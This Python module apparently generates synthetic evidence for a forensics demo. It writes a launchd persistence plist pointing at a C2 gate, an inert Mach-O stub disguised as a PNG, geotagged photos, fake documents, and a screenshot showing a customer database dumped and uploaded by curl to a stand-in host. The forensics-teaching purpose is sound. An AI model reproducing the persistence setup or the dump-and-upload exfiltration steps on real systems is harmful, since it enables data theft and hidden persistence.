"""Synthetic host files: launchd persistence plist, masqueraded implant, geotagged photos, documents."""

from __future__ import annotations

import io
import os
import plistlib
import random
import zipfile
from datetime import datetime
from pathlib import Path

from retrace.demo.constants import C2_DOMAIN, GATE_UA, VICTIM_NAME, at


def _set_mtime(path: Path, ts: datetime) -> None:
    os.utime(path, (ts.timestamp(), ts.timestamp()))


def write_launch_agent(path: Path) -> dict:
    job = {
        "Label": "com.acmesync.updater",
        "ProgramArguments": ["/Users/Shared/.acmesync/updater", "--gate", f"http://{C2_DOMAIN}/gate.php"],
        "RunAtLoad": True,
        "KeepAlive": True,
        "StandardOutPath": "/dev/null",
        "StandardErrorPath": "/dev/null",
    }
    path.write_bytes(plistlib.dumps(job, fmt=plistlib.FMT_XML))
    _set_mtime(path, at(9, 17, 3))
    return {"label": job["Label"]}


def write_masqueraded_implant(path: Path, rng: random.Random) -> dict:
    """A Mach-O header plus inert filler and the loader's config strings, named like a PNG."""
    header = bytes.fromhex("cffaedfe0c00000100000000020000001000000000000000")  # MH_MAGIC_64, arm64, MH_EXECUTE
    body = bytearray(rng.randbytes(48_000))
    strings = (f"\x00{GATE_UA}\x00/gate.php?id=\x00{C2_DOMAIN}\x00Global\\AcmeSyncMtx_7731\x00"
               "SYNTHETIC SAMPLE - NOT EXECUTABLE\x00").encode()
    body[20_000:20_000 + len(strings)] = strings
    path.write_bytes(header + bytes(body))
    _set_mtime(path, at(9, 16, 40))
    return {"size": path.stat().st_size}


def _rational(value: float, precision: int = 100) -> tuple[tuple[int, int], tuple[int, int], tuple[int, int]]:
    value = abs(value)
    deg = int(value)
    minutes_full = (value - deg) * 60
    minutes = int(minutes_full)
    seconds = round((minutes_full - minutes) * 60 * precision)
    return (deg, 1), (minutes, 1), (seconds, precision)


def make_photo(lat: float, lon: float, alt: float, taken: datetime, caption: str, rng: random.Random) -> bytes:
    import piexif
    from PIL import Image, ImageDraw

    img = Image.new("RGB", (960, 640), (236, 238, 232))
    draw = ImageDraw.Draw(img)
    for _ in range(14):  # marker scribbles on a whiteboard
        x, y = rng.randint(40, 880), rng.randint(60, 560)
        draw.line([(x, y), (x + rng.randint(40, 200), y + rng.randint(-30, 30))],
                  fill=rng.choice([(30, 60, 160), (170, 30, 30), (20, 120, 60)]), width=4)
    for i, line in enumerate(caption.split("\n")):
        draw.text((60, 40 + i * 28), line, fill=(25, 25, 25))
    stamp = taken.strftime("%Y:%m:%d %H:%M:%S").encode()
    exif = {
        "0th": {piexif.ImageIFD.Make: b"Apple", piexif.ImageIFD.Model: b"iPhone 15 Pro",
                piexif.ImageIFD.Software: b"18.1", piexif.ImageIFD.DateTime: stamp},
        "Exif": {piexif.ExifIFD.DateTimeOriginal: stamp, piexif.ExifIFD.DateTimeDigitized: stamp,
                 piexif.ExifIFD.LensModel: b"iPhone 15 Pro back triple camera 6.765mm f/1.78"},
        "GPS": {piexif.GPSIFD.GPSLatitudeRef: b"N" if lat >= 0 else b"S", piexif.GPSIFD.GPSLatitude: _rational(lat),
                piexif.GPSIFD.GPSLongitudeRef: b"E" if lon >= 0 else b"W", piexif.GPSIFD.GPSLongitude: _rational(lon),
                piexif.GPSIFD.GPSAltitudeRef: 0, piexif.GPSIFD.GPSAltitude: (int(alt * 10), 10)},
    }
    buf = io.BytesIO()
    img.save(buf, "JPEG", quality=82, exif=piexif.dump(exif))
    return buf.getvalue()


def make_png_screenshot(rng: random.Random) -> bytes:
    from PIL import Image, ImageDraw

    img = Image.new("RGB", (640, 360), (250, 250, 252))
    draw = ImageDraw.Draw(img)
    draw.rectangle([0, 0, 640, 36], fill=(40, 44, 52))
    draw.text((12, 10), "Terminal — ssh deploy@web01", fill=(230, 230, 230))
    for i, line in enumerate(["$ mysqldump shop customers > /tmp/c.sql", "$ zip -r export_2026-11-17.zip /tmp/c.sql",
                              "$ curl -T export_2026-11-17.zip http://cdn-acmesync.example/upload"]):
        draw.text((14, 52 + i * 22), line, fill=(20, 20, 20))
    buf = io.BytesIO()
    img.save(buf, "PNG")
    return buf.getvalue()


def make_pdf() -> bytes:
    from pypdf import PdfWriter

    w = PdfWriter()
    w.add_blank_page(612, 792)
    w.add_metadata({"/Title": "Q4 Salary Review — CONFIDENTIAL", "/Author": VICTIM_NAME, "/Creator": "Microsoft Word",
                    "/Producer": "macOS Version 15.1 Quartz PDFContext", "/CreationDate": "D:20261110143000Z",
                    "/ModDate": "D:20261117095811Z"})
    buf = io.BytesIO()
    w.write(buf)
    return buf.getvalue()


def make_staging_zip(rng: random.Random) -> bytes:
    first = ["Avery", "Blake", "Casey", "Devon", "Emery", "Finley", "Harper", "Jules", "Kendall", "Logan"]
    last = ["Nguyen", "Okafor", "Silva", "Kowalski", "Haddad", "Larsen", "Moreau", "Tanaka", "Ibrahim", "Novak"]
    rows = ["customer_id,name,email,card_last4"]
    for i in range(1, 501):
        f, l_ = rng.choice(first), rng.choice(last)
        rows.append(f"{10000 + i},{f} {l_},{f.lower()}.{l_.lower()}{i}@customers.example,{rng.randint(1000, 9999)}")
    payroll = ["employee,department,salary"] + [f"E{100 + i},{rng.choice(['ENG', 'OPS', 'SALES', 'HR'])},"
                                                 f"{rng.randint(60, 190) * 1000}" for i in range(80)]
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, content in (("customers_export.csv", "\n".join(rows)), ("payroll_q4.csv", "\n".join(payroll))):
            zi = zipfile.ZipInfo(name, date_time=(2026, 11, 17, 10, 2, 14))
            zi.compress_type = zipfile.ZIP_DEFLATED
            zf.writestr(zi, content)
    return buf.getvalue()
